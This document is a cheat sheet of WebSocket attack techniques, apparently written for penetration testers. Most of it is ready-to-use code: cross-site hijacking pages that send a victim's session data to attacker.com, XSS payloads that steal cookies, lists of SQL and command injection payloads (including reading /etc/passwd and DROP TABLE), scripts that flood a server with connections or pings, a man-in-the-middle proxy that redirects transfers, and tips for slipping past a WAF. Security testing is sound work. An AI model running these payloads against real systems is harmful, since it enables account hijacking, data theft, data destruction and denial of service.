# WebSocket Attacks

## Summary

WebSocket is a communication protocol that provides full-duplex communication channels over a single TCP connection. Unlike HTTP, WebSocket connections remain open, allowing real-time bidirectional data flow. The WebSocket handshake is an HTTP Upgrade request, making the initial connection susceptible to many HTTP-based attacks, while the persistent connection introduces its own attack surface including cross-site hijacking, injection, and message tampering.

## Tools

| Tool | Description |
|------|-------------|
| [wscat](https://github.com/websockets/wscat) | WebSocket client CLI tool |
| [websocat](https://github.com/vi/websocat) | Advanced WebSocket CLI client with Unix pipes |
| [Burp Suite](https://portswigger.net/burp) | WebSocket message interception and modification |
| [OWASP ZAP](https://www.zaproxy.org/) | WebSocket fuzzing and testing |
| [ws-harness](https://github.com/mfowl/ws-harness.py) | WebSocket harness for fuzzing with existing tools |
| [Socket Sleuth](https://github.com/snyk/socket-sleuth) | Burp extension for WebSocket testing |
| [wssip](https://github.com/nickhacks/wssip) | WebSocket manipulation proxy |

## WebSocket Handshake

```http
# Client request (Upgrade)
GET /ws HTTP/1.1
Host: target.com
Upgrade: websocket
Connection: Upgrade
Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==
Sec-WebSocket-Version: 13
Origin: http://target.com
Cookie: session=abc123

# Server response
HTTP/1.1 101 Switching Protocols
Upgrade: websocket
Connection: Upgrade
Sec-WebSocket-Accept: s3pPLMBiTxaQ9kYGzzhZRbK+xOo=
```

## Cross-Site WebSocket Hijacking (CSWSH)

The most critical WebSocket vulnerability — equivalent to CSRF for WebSocket connections. If the server doesn't validate the `Origin` header, an attacker's page can establish a WebSocket connection to the target using the victim's cookies.

### Detection

```javascript
// Host this on attacker.com — if it connects, the server is vulnerable
var ws = new WebSocket("wss://target.com/ws");
ws.onopen = function() {
    console.log("[+] CSWSH: Connection established from cross-origin!");
    ws.send(JSON.stringify({action: "getProfile"}));
};
ws.onmessage = function(event) {
    // Exfiltrate data received from the victim's session
    fetch("https://attacker.com/steal?data=" + encodeURIComponent(event.data));
};
```

### Exploitation Page

```html
<!DOCTYPE html>
<html>
<head><title>CSWSH PoC</title></head>
<body>
<script>
var ws = new WebSocket("wss://vulnerable-target.com/ws");
var exfil = "https://attacker.com/collect";

ws.onopen = function() {
    // The connection uses the victim's cookies automatically
    // Send commands as the victim
    ws.send(JSON.stringify({
        type: "command",
        action: "listUsers"
    }));

    ws.send(JSON.stringify({
        type: "command",
        action: "getSecrets"
    }));

    // Modify victim's data
    ws.send(JSON.stringify({
        type: "update",
        email: "attacker@evil.com"
    }));
};

ws.onmessage = function(event) {
    // Send all received data to attacker
    new Image().src = exfil + "?d=" + btoa(event.data);
};
</script>
<h1>Loading...</h1>
</body>
</html>
```

### CSWSH with STOMP Protocol

```html
<script>
// STOMP over WebSocket hijacking
var ws = new WebSocket("wss://target.com/ws/websocket");

ws.onopen = function() {
    // STOMP CONNECT frame
    ws.send("CONNECT\naccept-version:1.1\nheart-beat:0,0\n\n\0");
};

ws.onmessage = function(event) {
    if (event.data.startsWith("CONNECTED")) {
        // Subscribe to sensitive channels
        ws.send("SUBSCRIBE\nid:sub-0\ndestination:/user/queue/messages\n\n\0");
        ws.send("SUBSCRIBE\nid:sub-1\ndestination:/topic/admin\n\n\0");

        // Send a message as the victim
        ws.send("SEND\ndestination:/app/chat\ncontent-type:application/json\n\n" +
                JSON.stringify({message: "Hijacked!"}) + "\0");
    } else {
        // Exfiltrate received messages
        fetch("https://attacker.com/exfil", {
            method: "POST",
            body: event.data
        });
    }
};
</script>
```

## Authentication Issues

### Missing Authentication on WebSocket

```python
#!/usr/bin/env python3
"""Test WebSocket connection without authentication."""

import asyncio
import websockets
import json

async def test_no_auth():
    # Connect without any cookies or tokens
    async with websockets.connect("wss://target.com/ws") as ws:
        # Try accessing authenticated functionality
        await ws.send(json.dumps({"action": "getUsers"}))
        response = await ws.recv()
        print(f"[+] Response without auth: {response}")

asyncio.run(test_no_auth())
```

### Token Replay

```python
async def test_token_replay():
    """Test if expired/revoked tokens are accepted on WebSocket."""
    old_token = "eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0..."

    # Connect with an old/expired token
    headers = {"Authorization": f"Bearer {old_token}"}
    async with websockets.connect("wss://target.com/ws",
                                   extra_headers=headers) as ws:
        await ws.send(json.dumps({"action": "whoami"}))
        response = await ws.recv()
        print(f"[+] Expired token response: {response}")
```

### Auth Check Only at Handshake

```python
async def test_session_persistence():
    """Test if auth is only checked during handshake, not per-message."""
    # Connect with valid auth
    cookies = {"session": "valid_session_cookie"}
    async with websockets.connect("wss://target.com/ws",
                                   extra_headers={"Cookie": "session=valid_cookie"}) as ws:
        # Confirm connected
        await ws.send(json.dumps({"action": "ping"}))
        resp = await ws.recv()
        print(f"[+] Connected: {resp}")

        # Now: in another browser tab, log out / invalidate the session
        # Then continue sending messages on the existing WebSocket
        input("Press Enter after invalidating the session in another tab...")

        await ws.send(json.dumps({"action": "getProfile"}))
        resp = await ws.recv()
        print(f"[+] After session invalidation: {resp}")
        # If this still works, auth is only checked at handshake
```

## Injection Attacks Through WebSocket

### XSS via WebSocket Messages

```javascript
// If WebSocket messages are rendered in the DOM without sanitization
var ws = new WebSocket("wss://target.com/chat");
ws.onopen = function() {
    // Send XSS payload as a chat message
    ws.send(JSON.stringify({
        type: "message",
        content: "<img src=x onerror='fetch(\"https://attacker.com/steal?c=\"+document.cookie)'>"
    }));

    // SVG-based XSS
    ws.send(JSON.stringify({
        type: "message",
        content: "<svg onload='alert(document.domain)'>"
    }));

    // Event handler in HTML attributes
    ws.send(JSON.stringify({
        type: "message",
        content: "<div onmouseover='fetch(\"https://attacker.com/\"+document.cookie)'>hover me</div>"
    }));
};
```

### SQL Injection via WebSocket

```python
import asyncio
import websockets
import json

async def sqli_via_ws():
    async with websockets.connect("wss://target.com/ws") as ws:
        # Test for SQL injection in WebSocket message parameters
        payloads = [
            {"action": "search", "query": "' OR '1'='1"},
            {"action": "search", "query": "' UNION SELECT username,password FROM users--"},
            {"action": "getUser", "id": "1 OR 1=1"},
            {"action": "getUser", "id": "1; DROP TABLE users--"},
        ]
        for payload in payloads:
            await ws.send(json.dumps(payload))
            response = await ws.recv()
            print(f"Payload: {payload}")
            print(f"Response: {response}\n")

asyncio.run(sqli_via_ws())
```

### Command Injection via WebSocket

```python
async def cmdi_via_ws():
    async with websockets.connect("wss://target.com/ws") as ws:
        payloads = [
            {"action": "ping", "host": "127.0.0.1; id"},
            {"action": "ping", "host": "127.0.0.1 | cat /etc/passwd"},
            {"action": "diagnose", "target": "$(whoami)"},
            {"action": "lookup", "domain": "evil.com`id`"},
        ]
        for p in payloads:
            await ws.send(json.dumps(p))
            resp = await ws.recv()
            print(f"[*] {p} → {resp}")
```

## Denial of Service

### Connection Flooding

```python
import asyncio
import websockets

async def flood_connections(url, count=1000):
    """Open many WebSocket connections to exhaust server resources."""
    connections = []
    for i in range(count):
        try:
            ws = await websockets.connect(url)
            connections.append(ws)
            if i % 100 == 0:
                print(f"[+] Opened {i} connections")
        except Exception as e:
            print(f"[-] Failed at connection {i}: {e}")
            break
    print(f"[+] Total connections opened: {len(connections)}")
    # Keep connections alive
    await asyncio.sleep(300)
```

### Large Message Attack

```python
async def large_message_dos():
    """Send extremely large messages to consume server memory."""
    async with websockets.connect("wss://target.com/ws") as ws:
        # Send a very large payload
        large_payload = "A" * (10 * 1024 * 1024)  # 10 MB
        await ws.send(large_payload)
```

### Ping/Pong Flooding

```python
async def ping_flood():
    """Flood the server with WebSocket ping frames."""
    async with websockets.connect("wss://target.com/ws") as ws:
        while True:
            await ws.ping(b"A" * 125)  # Max ping payload
```

## Message Tampering

### Intercepting and Modifying Messages

```python
#!/usr/bin/env python3
"""WebSocket MITM proxy for message interception and modification."""

import asyncio
import websockets
import json

UPSTREAM = "wss://target.com/ws"

async def proxy_handler(client_ws, path):
    async with websockets.connect(UPSTREAM) as server_ws:
        async def client_to_server():
            async for message in client_ws:
                data = json.loads(message)
                print(f"[C→S] {data}")

                # Tamper with the message
                if data.get("action") == "transfer":
                    data["amount"] = 0.01  # Reduce amount
                    data["recipient"] = "attacker_account"  # Change recipient

                await server_ws.send(json.dumps(data))

        async def server_to_client():
            async for message in server_ws:
                data = json.loads(message)
                print(f"[S→C] {data}")

                # Modify server responses
                if "balance" in data:
                    data["balance"] = 999999  # Show fake balance to client

                await client_ws.send(json.dumps(data))

        await asyncio.gather(client_to_server(), server_to_client())

start_server = websockets.serve(proxy_handler, "localhost", 8765)
asyncio.get_event_loop().run_until_complete(start_server)
asyncio.get_event_loop().run_forever()
```

## SockJS Fallback Exploitation

When WebSocket is unavailable, SockJS falls back to HTTP-based transports:

```bash
# SockJS info endpoint — reveals server capabilities
curl https://target.com/ws/info
# {"websocket":true,"cookie_needed":false,"origins":["*:*"],"entropy":123456}

# XHR-streaming fallback — bypasses WebSocket-specific security controls
curl -X POST https://target.com/ws/123/abc/xhr
curl -X POST https://target.com/ws/123/abc/xhr_send \
  -H "Content-Type: application/json" \
  -d '["SEND\ndestination:/app/action\n\n{\"cmd\":\"exec\"}\u0000"]'

# JSONP fallback (if enabled) — potential for XSS
# https://target.com/ws/123/abc/jsonp?c=callbackFunction

# EventSource / iframe-based transports
curl https://target.com/ws/123/abc/eventsource
curl https://target.com/ws/123/abc/htmlfile?c=callback
```

## WebSocket as WAF/Firewall Bypass

```
# WebSocket upgrades may bypass WAF inspection
# Many WAFs only inspect HTTP request/response, not WebSocket frames

# Step 1: Establish WebSocket connection (passes WAF — it's a normal Upgrade)
GET /ws HTTP/1.1
Upgrade: websocket
Connection: Upgrade

# Step 2: Send attack payloads through the WebSocket tunnel
# WAF never sees these — they're in WebSocket frames, not HTTP
{"action": "query", "sql": "' UNION SELECT * FROM users--"}

# STOMP frames bypass nginx method restrictions
# nginx blocks POST /api/admin, but STOMP SEND after WS upgrade works:
# 1. GET /api/ws → 101 Upgrade
# 2. STOMP SEND destination:/app/admin/deleteUser
```

## Testing Methodology

### Manual Testing Checklist

```
1. DISCOVERY
   □ Identify WebSocket endpoints (Burp proxy, browser DevTools Network tab)
   □ Check for SockJS/STOMP/Socket.IO wrappers
   □ Identify message format (JSON, binary, custom)

2. AUTHENTICATION
   □ Connect without authentication — does it work?
   □ Connect with expired/invalid tokens
   □ Check if auth is re-validated per message or only at handshake
   □ Test token replay after logout

3. AUTHORIZATION
   □ Send messages intended for other roles (admin commands as user)
   □ Subscribe to channels/topics meant for other users
   □ Access other users' data via ID manipulation in messages

4. CROSS-SITE WEBSOCKET HIJACKING
   □ Check Origin header validation
   □ Test connection from an attacker-controlled origin
   □ Verify CSRF token requirement in handshake

5. INPUT VALIDATION
   □ Test for XSS in messages rendered in the UI
   □ Test for SQL injection in message parameters
   □ Test for command injection
   □ Send unexpected data types (string where int expected)
   □ Send malformed JSON / protocol frames

6. AVAILABILITY
   □ Test connection limits
   □ Test maximum message size
   □ Test message rate limits
   □ Send malformed WebSocket frames
```

### Automated Testing with wscat

```bash
# Connect to a WebSocket endpoint
wscat -c wss://target.com/ws

# Connect with custom headers
wscat -c wss://target.com/ws -H "Authorization: Bearer TOKEN" -H "Cookie: session=abc"

# Connect with subprotocol
wscat -c wss://target.com/ws -s graphql-transport-ws

# Send a message and wait for response
echo '{"action":"getUser","id":1}' | wscat -c wss://target.com/ws -w 2

# Pipe payloads from a file
cat payloads.txt | while read line; do
    echo "$line" | wscat -c wss://target.com/ws -w 1 2>/dev/null
done
```

## References

- [OWASP WebSocket Security](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/11-Client-side_Testing/10-Testing_WebSockets)
- [PayloadsAllTheThings - WebSocket](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Web%20Sockets)
- [HackTricks - WebSocket Attacks](https://book.hacktricks.wiki/en/pentesting-web/cross-site-websocket-hijacking-cswsh.html)
- [PortSwigger - WebSocket Vulnerabilities](https://portswigger.net/web-security/websockets)
- [RFC 6455 - The WebSocket Protocol](https://datatracker.ietf.org/doc/html/rfc6455)
- [Christian Schneider - Cross-Site WebSocket Hijacking](https://christian-schneider.net/CrossSiteWebSocketHijacking.html)
